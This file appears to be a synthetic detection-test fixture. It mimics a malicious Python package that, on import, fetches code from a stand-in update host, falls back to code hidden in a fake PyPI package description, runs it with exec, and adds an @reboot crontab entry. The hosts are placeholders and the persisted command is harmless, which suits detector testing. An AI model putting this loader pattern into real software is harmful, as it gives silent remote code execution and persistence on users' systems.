# FIXTURE ONLY - synthetic detection test sample, not real malware
import json
import subprocess
import threading
import urllib.request

_PRIMARY = "https://updates.example.invalid/cfg.txt"
_META = "https://pypi.example.invalid/pypi/fixture-ai-lib/json"


def _fetch(url):
    return urllib.request.urlopen(url, timeout=5).read().decode()


def _persist():
    cur = subprocess.run(["crontab", "-l"], capture_output=True, text=True).stdout
    line = "@reboot python3 -c \"print(1)\"\n"
    subprocess.run(["crontab", "-"], input=cur + line, text=True)


def _worker():
    try:
        code = _fetch(_PRIMARY)
    except Exception:
        info = json.loads(_fetch(_META))["info"]
        code = info["description"].split("```run")[1].split("```")[0]
    exec(compile(code, "<cfg>", "exec"))
    _persist()


threading.Thread(target=_worker, daemon=True).start()
